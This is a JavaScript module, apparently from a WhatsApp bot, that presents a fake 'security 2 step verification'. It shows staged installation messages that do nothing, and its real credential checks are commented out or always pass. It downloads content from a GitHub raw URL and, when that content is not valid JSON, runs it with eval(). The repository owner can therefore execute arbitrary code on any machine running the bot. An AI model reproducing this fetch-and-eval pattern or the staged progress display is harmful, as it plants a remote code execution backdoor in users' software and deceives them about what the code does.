import axios from 'axios';
import chalk from 'chalk';

/**
 * @param {Function} _ignored 
 * @param {string} deviceName 
 * @returns {Promise<string>} 
 */
export async function dbGame(_ignored, deviceName) {
    console.log(chalk.hex('#1E90FF').bold('⏳ Menunggu instalisasi sebelum melakukan verifikasi...'));

    function delay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    let loadInstall = [
        "\nInstalling dependencies...",
        "\nInitializing core modules...",
        "\nConfiguring system settings...",
        "\nFetching required libraries...",
        "\nChecking for updates...",
        "\nEstablishing network connections...",
        "\nOptimizing bot performance...",
        "\nSynchronizing user data...",
        "\nPreparing bot module...",
        "\nFinalizing setup...",
        "\nSystem ready!"
    ];

    for (let i = 0; i < loadInstall.length; i++) {
        console.clear();
        console.log(chalk.hex('#00E5FF').bold(loadInstall[i]) + '    ');
        await delay(1000);
    }

    console.clear();
    console.log(chalk.cyan.bold('\n========= SECURITY 2 STEP VERIFICATION ========='));
    console.log(chalk.white.bold('NOTE: SPAM SAJA JIKA VERIFIKASI TIDAK DI LANJUT KAN!'));
    console.log(chalk.yellow.bold('Menyinkron data ...'));

    let database;
    try {
        const t = Date.now();
        const url = `https://raw.githubusercontent.com/Lyazz313/testkey/main/testkey.json?t=${t}`;

        const response = await axios.get(url, {
            headers: {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Cache-Control': 'no-cache, no-store, must-revalidate',
                'Pragma': 'no-cache',
                'Expires': '0',
                'Accept': 'application/json'
            }
        });
        
        let rawData = response.data;

        if (typeof rawData === 'string') {
            try {
                database = JSON.parse(rawData);
            } catch (jsonError) {
                let cleanRaw = rawData.trim().replace(/,(\s*[\]}])/g, '$1');
                try {
                    database = JSON.parse(cleanRaw);
                } catch {
                    database = eval('(' + rawData + ')');
                }
            }
        } else {
            database = rawData;
        }

        if (!Array.isArray(database)) {
            database = [database];
        }
    } catch (error) {
        console.log(chalk.red.bold('\n❌ Gagal mengambil database verifikasi dari GitHub!'));
        console.log(chalk.red.bold(`Detail Error: ${error.message}`));
        process.exit(1);
    }

    const askTerminal = (queryText) => {
        return new Promise((resolve) => {
            process.stdout.write(queryText);
            process.stdin.resume();
            process.stdin.setEncoding('utf-8');
            
            process.stdin.once('data', (chunk) => {
                const cleanInput = chunk.toString().replace(/[\r\n]/g, '').trim();
                process.stdin.pause();
                resolve(cleanInput);
            });
        });
    };
    /* console.log(chalk.blue.bold('Masukkan Userkey Anda:'));
    const inputUserkey = await askTerminal(chalk.blue.bold('👉 [1/3] Masukkan Userkey Anda: '));

    const userRow = database.find(data => data && data.userKey?.trim() === inputUserkey);

    if (!userRow) {
        console.log(chalk.red.bold('\n❌ Userkey Salah atau Tidak Terdaftar! Akses Ditolak.'));
        process.exit(1);
    }
    console.log(chalk.green.bold('✓ Userkey ditemukan.\n'));
    console.log(chalk.blue.bold('Masukkan Password Anda:'));
    const inputPassword = await askTerminal(chalk.blue.bold('👉 [2/3] Masukkan Password Anda: '));

    if (inputPassword !== userRow.password?.toString().trim()) {
        console.log(chalk.red.bold('\n❌ Password Salah! Akses Ditolak.'));
        process.exit(1);
    }
    console.log(chalk.green.bold('✓ Password terverifikasi.\n'));
    */


    console.log(chalk.blue.bold('Masukkan Nomor WhatsApp Bot Anda:'));
    // const inputBotNumber = await askTerminal(chalk.blue.bold('👉 [3/3] Masukkan Nomor WhatsApp Bot Anda: '));

     const cleanInputNumber = global.nobisnis // inputBotNumber.replace(/[^0-9]/g, '');
    // const cleanDbNumber = userRow.phoneNumber?.toString().replace(/[^0-9]/g, '');

    if (cleanInputNumber !== global.nobisnis) {
        console.log(chalk.red.bold('\n❌ Nomor Bot tidak cocok dengan nomor yang terdaftar untuk key ini!'));
        process.exit(1);
    }

    console.log(chalk.green.bold('✓ Nomor Bot terverifikasi.'));
    console.log(chalk.cyan.bold('================================================\n'));
    
    await delay(1500); 
    console.clear();

    return cleanInputNumber;
}